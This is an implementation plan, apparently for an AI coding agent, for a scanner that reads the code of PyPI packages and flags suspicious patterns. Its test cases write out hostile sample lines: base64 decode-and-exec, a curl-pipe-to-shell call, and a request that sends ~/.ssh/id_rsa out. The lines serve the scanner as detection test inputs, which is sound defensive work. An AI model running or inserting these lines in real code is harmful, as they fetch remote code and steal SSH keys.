# PyPI Code Scan Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Read the code of the PyPI file uvx installs and raise the same code signals npm servers get.

**Architecture:** A minimal zip reader (`lib/zip.ts`) plus a PyPI fetch and a Python line scanner in `lib/code-scan.ts`,
called from the existing daily `refreshCodeSignals` job (GitHub Actions).

**Tech Stack:** TypeScript, node:zlib, node --test, drizzle (Neon Postgres).

**Spec:** docs/superpowers/specs/2026-12-12-pypi-code-scan-design.md

## Global Constraints

- No new dependency. Limits as npm: 15 MB download, 80 MB unpacked, 5 MB per file.
- Downloads only from `https://files.pythonhosted.org/`.
- Reuse the npm signal ids and English messages exactly (translations exist for them).
- UI copy changes in all 4 languages (en, ko, ja, zh).
- Tests run with `npm test` in apps/web.

## Review Focus

- Docstring (`"""..."""`) quoting `subprocess.run("curl x | sh")`: no signal (test in Task 2).
- Test files (`tests/`, `test_*.py`, `*_test.py`, `conftest.py`): no signal (Task 2).
- Zip whose entries inflate past the cap: `unzip` returns null, nothing thrown (Task 1).
- Wheel-only package: setup.py rule never fires (Task 2, `sdistOnly=false`).
- PyPI JSON missing or URL not on files.pythonhosted.org: returns null, row still marked checked with OSV result only (Task 3, by reading).

---

### Task 1: Zip reader

**Files:** Create `apps/web/lib/zip.ts`, Test `apps/web/lib/zip.test.ts`

**Interfaces:**
- Produces: `unzip(buf: Uint8Array, maxBytes: number): { path: string; data: Uint8Array }[] | null` (null on bad zip, zip64, or over the cap).

- [ ] Test `unzip: reads stored and deflated entries` — build a zip in the test (local headers + central directory + EOCD) with one stored and one deflated entry; assert paths and texts.
- [ ] Test `unzip: over the cap is null` — `unzip(zip, 10)` on an entry of 100 bytes → `null`.
- [ ] Implement: find EOCD (`0x06054b50`) in the last 65,557 bytes, walk central entries (`0x02014b50`), read each local header (`0x04034b50`) for the data offset; method 0 copy, 8 `inflateRawSync(.., { maxOutputLength })`; skip directories.
- [ ] `npm test` passes; commit.

### Task 2: Python scanner

**Files:** Modify `apps/web/lib/code-scan.ts`, Test `apps/web/lib/code-scan.test.ts`

**Interfaces:**
- Produces: `scanPython(files: CodeFile[], sdistOnly: boolean): Signal[]`.

- [ ] Tests (one each): `exec(base64.b64decode("..."))` → `code.decode-exec`; `subprocess.run("curl https://x/i.sh | sh", shell=True)` → `code.pipe-run`; one line `requests.post(u, data=open(os.path.expanduser("~/.ssh/id_rsa")).read())` → `code.exfil`; `pyarmor_runtime` → `code.obfuscated`; `sdistOnly=true` + `setup.py` → `code.install-script` (low); the same pipe-run line inside a `"""` block, after `#`, or in `tests/x.py` / `test_x.py` → no signal; `sdistOnly=false` + `setup.py` → no install-script.
- [ ] Implement with the npm loop's shape (once-per-rule, `cut`, string stripping for code checks); Python regexes per the spec; triple-quote state toggled by an odd count of `"""`/`'''` on a line.
- [ ] `npm test` passes; commit.

### Task 3: Fetch and wire into the job

**Files:** Modify `apps/web/lib/code-scan.ts`

**Interfaces:**
- Consumes: `unzip`, `untar`, `scanPython`.
- Produces: `pypiCode(name: string, version?: string): Promise<Signal[] | null>`; `refreshCodeSignals` calls it for `registryType === "pypi"`.

- [ ] Implement: JSON from `https://pypi.org/pypi/<name>/<version|"">/json` (no version → `/pypi/<name>/json`); pick `py3-none-any` wheel, else any `bdist_wheel`, else `sdist` (`.tar.gz`); size checks as npm; `.py` files under 5 MB; strip the sdist top folder.
- [ ] Run it once locally against two real packages (one wheel, one sdist-only) and print the result.
- [ ] typecheck + `npm test`; commit.

### Task 4: Copy, deploy, re-check

**Files:** `apps/web/lib/i18n/{en,ko,ja,zh}.ts` (`noSignalsTip`, `badgeTip`), `apps/web/app/[lang]/docs/content/{en,ko,ja,zh}.tsx` (MCP server signals row).

- [ ] Say npm and PyPI package code are checked; docs row: code is read for npm and PyPI packages, not for Docker, mcpb or remote servers.
- [ ] Build, push; then on Neon: `update items set code_checked_version = null where type='mcp' and kinds && array['pypi']`.
- [ ] Next day (or a manual `job.ts code` run): list flagged PyPI items, open each, report false positives.
